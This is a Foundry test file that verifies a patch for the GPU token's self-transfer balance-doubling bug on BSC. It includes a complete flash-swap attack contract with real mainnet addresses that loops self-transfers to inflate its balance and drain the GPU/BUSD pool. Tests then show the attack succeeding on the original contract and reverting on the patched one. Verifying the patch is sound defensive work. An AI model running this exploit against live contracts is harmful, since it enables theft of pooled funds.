// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the GPU token (BSC, May 2024) self-transfer doubling.
//
// The fix (patch/fix.diff): the inherited base ERC20 _transfer() writes the sender's
// debit first and only then reads _balances[recipient] for the credit, instead of
// caching both balances up front. On a self-transfer the credit now starts from the
// debited balance, so the balance is unchanged. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/GPU.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-05-GPU_exp --match-path test/GPU_patch.sol -vv

IERC20 constant GPU = IERC20(0xf51CBf9F8E089Ca48e454EB79731037a405972ce);
IERC20 constant BUSD = IERC20(0x55d398326f99059fF775485246999027B3197955);
IUniswapV2Pair constant BUSD_WBNB_PAIR = IUniswapV2Pair(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
IUniswapV2Router constant ROUTER = IUniswapV2Router(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
address constant GPU_BUSD_PAIR = 0x61373083F4dEef88ba449AD82218059781962D76;

function _path(address a, address b) pure returns (address[] memory p) {
    p = new address[](2);
    p[0] = a;
    p[1] = b;
}

/// The DeFiHackLabs attack from test/GPU_exp.sol (pancakeCall copied verbatim), moved
/// into its own contract so it can run against both versions.
contract GPUAttacker {
    function run() external {
        BUSD.approve(address(ROUTER), type(uint256).max);
        GPU.approve(address(ROUTER), type(uint256).max);
        BUSD_WBNB_PAIR.swap(22_600 ether, 0, address(this), "0x42");
    }

    function pancakeCall(address, uint256 amount0, uint256, bytes calldata) external {
        // Buy tokens with flashloaned busd
        _swap(amount0, BUSD, GPU);

        // Self transfer tokens to double tokens on each transfer
        for (uint256 i = 0; i < 87; i++) {
            GPU.transfer(address(this), GPU.balanceOf(address(this)));
        }

        // Sell all tokens to busd
        _swap(type(uint112).max, GPU, BUSD);

        // Payback flashloan
        uint256 feeAmount = (amount0 * 3) / 1000 + 1;
        BUSD.transfer(address(BUSD_WBNB_PAIR), amount0 + feeAmount);
    }

    function _swap(uint256 amountIn, IERC20 tokenA, IERC20 tokenB) private {
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amountIn, 0, _path(address(tokenA), address(tokenB)), address(this), block.timestamp
        );
    }
}

contract GPUPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xf51cbf9f8e089ca48e454eb79731037a405972ce.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 38_539_572);
        vm.label(address(GPU), "GPU");
        vm.label(address(BUSD), "BUSD");
        vm.label(GPU_BUSD_PAIR, "GPU/BUSD pair");
    }

    function _applyPatch() internal {
        vm.etch(address(GPU), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// An honest holder: buys GPU from the pool with BUSD, like any user.
    function _buyGpu(address user, uint256 busdIn) internal returns (uint256 gpuOut) {
        deal(address(BUSD), user, busdIn);
        vm.startPrank(user);
        BUSD.approve(address(ROUTER), busdIn);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            busdIn, 0, _path(address(BUSD), address(GPU)), user, block.timestamp
        );
        vm.stopPrank();
        gpuOut = GPU.balanceOf(user);
    }

    /// Control: the unpatched token lets the attacker double its GPU and drain the pool.
    function test_vulnerable_selfTransferDrainsPool() public {
        uint256 poolBefore = BUSD.balanceOf(GPU_BUSD_PAIR);
        GPUAttacker attacker = new GPUAttacker();
        attacker.run();
        uint256 profit = BUSD.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pool BUSD before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSD after", BUSD.balanceOf(GPU_BUSD_PAIR), 18);
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", profit, 18);
        assertGt(profit, 32_000 ether, "vulnerable GPU pool should be drained");
    }

    /// The patched token: self-transfers no longer mint, the dump cannot be paid for,
    /// and the whole flash-swap reverts. The pool keeps its BUSD.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBusdBefore = BUSD.balanceOf(GPU_BUSD_PAIR);
        uint256 poolGpuBefore = GPU.balanceOf(GPU_BUSD_PAIR);
        uint256 supplyBefore = GPU.totalSupply();
        GPUAttacker attacker = new GPUAttacker();
        vm.expectRevert(bytes("TransferHelper: TRANSFER_FROM_FAILED"));
        attacker.run();
        emit log_named_decimal_uint("patched: pool BUSD after", BUSD.balanceOf(GPU_BUSD_PAIR), 18);
        assertEq(BUSD.balanceOf(GPU_BUSD_PAIR), poolBusdBefore, "pool BUSD untouched");
        assertEq(GPU.balanceOf(GPU_BUSD_PAIR), poolGpuBefore, "pool GPU untouched");
        assertEq(BUSD.balanceOf(address(attacker)), 0, "attacker gains no BUSD");
        assertEq(GPU.totalSupply(), supplyBefore, "no GPU created");
    }

    /// The patched token: a self-transfer leaves the balance unchanged (the bug's own
    /// trigger, run by an honest holder).
    function test_patched_selfTransferKeepsBalance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 bal = _buyGpu(alice, 1_000 ether);
        assertGt(bal, 0);
        emit log_named_decimal_uint("patched: alice GPU before self-transfer", bal, 18);
        vm.startPrank(alice);
        for (uint256 i = 0; i < 5; i++) {
            GPU.transfer(alice, GPU.balanceOf(alice));
        }
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice GPU after 5 self-transfers", GPU.balanceOf(alice), 18);
        assertEq(GPU.balanceOf(alice), bal, "self-transfer must not change the balance");
    }

    /// The patched token still moves tokens between two holders and sells into the pool.
    function test_patched_transferAndSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 bal = _buyGpu(alice, 1_000 ether);
        uint256 amount = bal / 2;

        vm.prank(alice);
        GPU.transfer(bob, amount);
        assertEq(GPU.balanceOf(alice), bal - amount, "alice debited");
        assertEq(GPU.balanceOf(bob), amount, "bob credited");

        vm.startPrank(bob);
        GPU.approve(address(ROUTER), amount);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, _path(address(GPU), address(BUSD)), bob, block.timestamp
        );
        vm.stopPrank();
        emit log_named_decimal_uint("patched: bob BUSD from selling half", BUSD.balanceOf(bob), 18);
        assertGt(BUSD.balanceOf(bob), 0, "sell works");
        assertLt(GPU.balanceOf(bob), amount, "bob's GPU went to the pool");
    }
}
